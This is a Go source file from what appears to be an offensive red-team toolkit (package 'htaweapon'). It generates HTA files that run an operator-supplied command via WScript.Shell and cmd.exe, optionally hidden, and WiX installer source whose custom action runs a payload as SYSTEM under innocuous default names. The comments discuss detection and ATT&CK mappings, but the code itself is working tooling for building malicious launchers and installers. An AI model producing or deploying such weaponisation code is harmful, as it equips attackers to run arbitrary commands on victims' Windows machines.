// Package htaweapon generates HTA and WiX artefacts — the two launchers on the
// requested output list that CANNOT CARRY SHELLCODE, which is the first thing
// this package has to say about itself.
//
// AN HTA IS NOT A SHELLCODE CONTAINER. mshta.exe runs HTML and script. There is
// no instruction pointer to hand raw bytes to: a script engine cannot allocate
// executable memory and jump into it without reaching through something else —
// .NET reflection, an ActiveX object, a dropped file. So an HTA belongs on the
// same axis as a LNK: it carries a COMMAND, and the command fetches or starts
// the thing that actually runs. Putting HTA on a list beside XLL and DLL
// conflates a launcher with a loader, and an operator who makes that assumption
// loses an engagement step to it.
//
// AN MSI IS NOT GENERATED HERE AT ALL. A real Windows Installer package is an
// OLE compound document carrying the Installer table schema; writing that from
// scratch is a project in its own right, and none of wixl, msibuild, msiinfo or
// gcab is installed on the host this was written on. What this package produces
// is WiX SOURCE for an operator to compile elsewhere, plus the exact command to
// do it. That is useful. It is not MSI support, and WiXSource() says so in its
// own output.
//
// NEITHER CAN BE EXECUTED FROM HERE. Both are generated and linted; no Windows
// host was involved. Every claim in this package is at the "generated" tier.
package htaweapon

import (
	"fmt"
	"strings"
)

// Engine is the script engine the HTA uses.
type Engine string

const (
	// EngineJScript is the default. Its string handling is less awkward than
	// VBScript's for the quoting this has to survive.
	EngineJScript Engine = "jscript"
	// EngineVBScript exists because some environments log JScript more loudly,
	// and because an operator may simply prefer it.
	EngineVBScript Engine = "vbscript"
)

// HTASpec is one HTA request.
type HTASpec struct {
	// Command is what runs on the target. It is NOT shellcode — see the package
	// comment. A PowerShell line, a curl, a copied file.
	Command string
	// Engine selects JScript or VBScript.
	Engine Engine
	// Title is the window title. It shows if the window is visible at all, so
	// it should look like whatever the pretext claims.
	Title string
	// Hidden shrinks the window to nothing and closes it immediately. It does
	// NOT make mshta invisible: the process, its command line and its parent
	// are all still there.
	Hidden bool
	// ShowWindow runs the command with a visible window, which is occasionally
	// what a pretext needs ("the installer is running").
	ShowWindow bool
}

// HTAResult is the generated artefact.
type HTAResult struct {
	HTML     string   `json:"html"`
	Delivery string   `json:"delivery"`
	RestGaps []string `json:"restGaps"`
	ATTACK   string   `json:"attack"`
}

// escJS escapes a string for a JScript double-quoted literal. Backslash first,
// or the escapes introduced afterwards get escaped again.
func escJS(s string) string {
	s = strings.ReplaceAll(s, `\`, `\\`)
	s = strings.ReplaceAll(s, `"`, `\"`)
	s = strings.ReplaceAll(s, "\r", `\r`)
	s = strings.ReplaceAll(s, "\n", `\n`)
	return s
}

// escVB doubles quotes, which is VBScript's only string escape. A newline
// cannot be expressed inside a VBScript literal at all, so it is spliced with
// a chr() concatenation rather than silently dropped.
func escVB(s string) string {
	s = strings.ReplaceAll(s, `"`, `""`)
	s = strings.ReplaceAll(s, "\r\n", `" & chr(13) & chr(10) & "`)
	s = strings.ReplaceAll(s, "\n", `" & chr(10) & "`)
	s = strings.ReplaceAll(s, "\r", `" & chr(13) & "`)
	return s
}

// escHTMLAttr escapes a value for an HTML attribute.
func escHTMLAttr(s string) string {
	s = strings.ReplaceAll(s, "&", "&amp;")
	s = strings.ReplaceAll(s, `"`, "&quot;")
	s = strings.ReplaceAll(s, "<", "&lt;")
	s = strings.ReplaceAll(s, ">", "&gt;")
	return s
}

// HTA generates the artefact.
func HTA(s HTASpec) (HTAResult, error) {
	if strings.TrimSpace(s.Command) == "" {
		return HTAResult{}, fmt.Errorf("htaweapon: an HTA carries a command and none was given")
	}
	if s.Engine == "" {
		s.Engine = EngineJScript
	}
	if s.Engine != EngineJScript && s.Engine != EngineVBScript {
		return HTAResult{}, fmt.Errorf("htaweapon: unknown engine %q (want jscript or vbscript)",
			s.Engine)
	}
	title := s.Title
	if title == "" {
		title = "Document"
	}

	show := 0
	if s.ShowWindow {
		show = 1
	}

	var script string
	switch s.Engine {
	case EngineVBScript:
		script = fmt.Sprintf(`<script language="VBScript">
Sub RunIt()
  Dim sh
  Set sh = CreateObject("WScript.Shell")
  ' Run(cmd, windowStyle, waitOnReturn). waitOnReturn is False so the HTA can
  ' close immediately; with True, mshta would stay alive for the whole command
  ' and sit in the process list next to its own child.
  sh.Run "cmd.exe /c " & "%s", %d, False
  %s
End Sub
RunIt()
</script>`, escVB(s.Command), show, closeCall(s.Hidden, EngineVBScript))
	default:
		script = fmt.Sprintf(`<script language="JScript">
(function () {
  var sh = new ActiveXObject("WScript.Shell");
  // Run(cmd, windowStyle, waitOnReturn). waitOnReturn is false so the HTA can
  // close immediately; with true, mshta would stay alive for the whole command
  // and sit in the process list next to its own child.
  sh.Run("cmd.exe /c " + "%s", %d, false);
  %s
})();
</script>`, escJS(s.Command), show, closeCall(s.Hidden, EngineJScript))
	}

	var head strings.Builder
	head.WriteString("<html>\n<head>\n")
	fmt.Fprintf(&head, "<title>%s</title>\n", escHTMLAttr(title))
	// HTA:APPLICATION is what makes mshta treat this as a trusted application
	// rather than a web page — without it the script runs in the Internet zone
	// and ActiveXObject is blocked. It is also the single best static signature
	// for an HTA, which the paired rule uses.
	head.WriteString(`<hta:application id="app"`)
	if s.Hidden {
		// A 0x0 window still appears in the taskbar for an instant on some
		// builds. "windowState=minimize" is quieter in practice, and neither
		// hides the mshta.exe process.
		head.WriteString(` border="none" caption="no" showintaskbar="no" windowstate="minimize"`)
		head.WriteString(` navigable="no" scroll="no" sysmenu="no"`)
	}
	head.WriteString(" />\n")
	head.WriteString("</head>\n<body>\n")
	if !s.Hidden {
		fmt.Fprintf(&head, "<p>%s</p>\n", escHTMLAttr(title))
	}
	head.WriteString(script)
	head.WriteString("\n</body>\n</html>\n")

	return HTAResult{
		HTML: head.String(),
		Delivery: "mshta.exe <path-or-URL>. mshta accepts an http(s) URL directly, which is the " +
			"usual reason this format is chosen — no file has to be written to disk first. That " +
			"same property is why `mshta http...` on a command line is a high-confidence " +
			"detection on its own.",
		ATTACK: "T1218.005",
		RestGaps: []string{
			"THIS CARRIES A COMMAND, NOT SHELLCODE. mshta runs script; there is no way to hand " +
				"raw bytes an instruction pointer from here. If the goal is to run shellcode, the " +
				"command has to fetch or start something that can — a dylib, an XLL, an EXE from " +
				"pkg/scwrap or loader/sc. An HTA is a launcher, like a LNK.",
			"cmd.exe /c IS IN THE CHAIN. The command is run through cmd.exe, so the process tree " +
				"is mshta.exe -> cmd.exe -> whatever, which is one of the most-alerted-on parent/" +
				"child pairs on Windows. Running the target directly would remove one link but " +
				"break every command that uses shell syntax, so this does not try to be clever " +
				"about it.",
			"\"Hidden\" HIDES A WINDOW, NOT A PROCESS. mshta.exe, its full command line and its " +
				"parent are all visible to process-creation telemetry regardless.",
			"ActiveXObject / WScript.Shell ARE THE POINT AND THE SIGNATURE. An HTA that does " +
				"nothing cannot be told from a document; one that runs a command must reach " +
				"WScript.Shell, and that string is trivially detectable.",
			"NOT EXECUTED. No Windows host was involved in building this. The HTML is generated " +
				"and the escaping is tested; whether a particular Windows build and AV " +
				"configuration runs it is unknown from here.",
			"NO AMSI CONSIDERATION. Script content is handed to AMSI on current Windows. Nothing " +
				"here obfuscates, splits or encodes the command, and nothing here claims to " +
				"bypass anything.",
		},
	}, nil
}

func closeCall(hidden bool, e Engine) string {
	if !hidden {
		return "// the window stays until the user closes it"
	}
	if e == EngineVBScript {
		return "window.close()"
	}
	return "window.close();"
}

// WiXSpec describes the WiX source to emit.
type WiXSpec struct {
	// ProductName and Manufacturer are what the Windows installer UI and the
	// installed-programs list show.
	ProductName  string
	Manufacturer string
	Version      string
	// PayloadName is the file the package installs.
	PayloadName string
	// RunCommand is an optional custom action: a command run during install.
	// This is the part that makes an MSI interesting offensively and the part
	// that msiexec logs most loudly.
	RunCommand string
}

// WiXResult carries the source and the honesty about what it is not.
type WiXResult struct {
	Source    string   `json:"source"`
	BuildWith string   `json:"buildWith"`
	RestGaps  []string `json:"restGaps"`
	ATTACK    string   `json:"attack"`
}

func escXML(s string) string {
	s = strings.ReplaceAll(s, "&", "&amp;")
	s = strings.ReplaceAll(s, "<", "&lt;")
	s = strings.ReplaceAll(s, ">", "&gt;")
	s = strings.ReplaceAll(s, `"`, "&quot;")
	s = strings.ReplaceAll(s, "'", "&apos;")
	return s
}

// WiXSource emits a WiX v3 source file.
//
// IT DOES NOT PRODUCE AN MSI. Read the rest-gaps. The name of this function is
// WiXSource for that reason — calling it MSI() would be the lie.
func WiXSource(s WiXSpec) (WiXResult, error) {
	if strings.TrimSpace(s.PayloadName) == "" {
		return WiXResult{}, fmt.Errorf("htaweapon: WiX source needs a payload file name")
	}
	if s.ProductName == "" {
		s.ProductName = "Update"
	}
	if s.Manufacturer == "" {
		s.Manufacturer = "Contoso"
	}
	if s.Version == "" {
		s.Version = "1.0.0"
	}

	custom := ""
	seq := ""
	if strings.TrimSpace(s.RunCommand) != "" {
		// Deferred + impersonate=no is what makes a custom action run as
		// SYSTEM, which is the entire offensive interest in an MSI — and the
		// exact combination that stands out in an msiexec log.
		custom = fmt.Sprintf(`
    <CustomAction Id="RunPayload" Directory="INSTALLFOLDER"
                  ExeCommand="%s"
                  Execute="deferred" Impersonate="no" Return="ignore" />`,
			escXML(s.RunCommand))
		seq = `
    <InstallExecuteSequence>
      <Custom Action="RunPayload" After="InstallFiles">NOT Installed</Custom>
    </InstallExecuteSequence>`
	}

	src := fmt.Sprintf(`<?xml version="1.0" encoding="utf-8"?>
<!-- Generated by pkg/htaweapon. THIS IS WiX SOURCE, NOT AN MSI.
     Compile it on a host that has the WiX toolset or msitools:
         wixl -o out.msi this.wxs                  (msitools, Linux/macOS)
         candle this.wxs && light -out out.msi this.wixobj   (WiX v3, Windows)
     Neither is installed on the host that generated this file, so nothing here
     has been compiled or run. -->
<Wix xmlns="http://schemas.microsoft.com/wix/2006/wi">
  <Product Id="*" Name="%s" Language="1033" Version="%s"
           Manufacturer="%s" UpgradeCode="PUT-A-FRESH-GUID-HERE">
    <Package InstallerVersion="200" Compressed="yes" InstallScope="perMachine" />
    <MajorUpgrade DowngradeErrorMessage="A newer version is already installed." />
    <MediaTemplate EmbedCab="yes" />

    <Directory Id="TARGETDIR" Name="SourceDir">
      <Directory Id="ProgramFiles64Folder">
        <Directory Id="INSTALLFOLDER" Name="%s" />
      </Directory>
    </Directory>

    <ComponentGroup Id="Payload" Directory="INSTALLFOLDER">
      <Component Id="PayloadFile" Guid="*">
        <File Id="PayloadFileId" Source="%s" KeyPath="yes" />
      </Component>
    </ComponentGroup>

    <Feature Id="Main" Title="%s" Level="1">
      <ComponentGroupRef Id="Payload" />
    </Feature>%s%s
  </Product>
</Wix>
`, escXML(s.ProductName), escXML(s.Version), escXML(s.Manufacturer),
		escXML(s.ProductName), escXML(s.PayloadName), escXML(s.ProductName), custom, seq)

	return WiXResult{
		Source:    src,
		BuildWith: "wixl -o out.msi <file>.wxs   (msitools)   or   candle + light   (WiX v3 on Windows)",
		ATTACK:    "T1218.007",
		RestGaps: []string{
			"NO MSI IS PRODUCED. This is source. A Windows Installer package is an OLE compound " +
				"document with the Installer table schema inside it; none of wixl, msibuild, " +
				"msiinfo or gcab is installed on the host that generated this, so nothing was " +
				"compiled, nothing was linted by a real toolchain and nothing was installed.",
			"THE UpgradeCode IS A PLACEHOLDER. It must be replaced with a fresh GUID, or two " +
				"packages built from this template will consider each other upgrades.",
			"A DEFERRED, NON-IMPERSONATING CUSTOM ACTION RUNS AS SYSTEM. That is the offensive " +
				"point and also the loudest line in the msiexec log — Execute=\"deferred\" with " +
				"Impersonate=\"no\" is a standard hunt query.",
			"msiexec /i WITH A REMOTE PATH is itself a well-known technique; this template says " +
				"nothing about delivery and does not make it quieter.",
			"UNSIGNED. An unsigned MSI prompts, and in managed environments is often blocked " +
				"outright by policy.",
		},
	}, nil
}
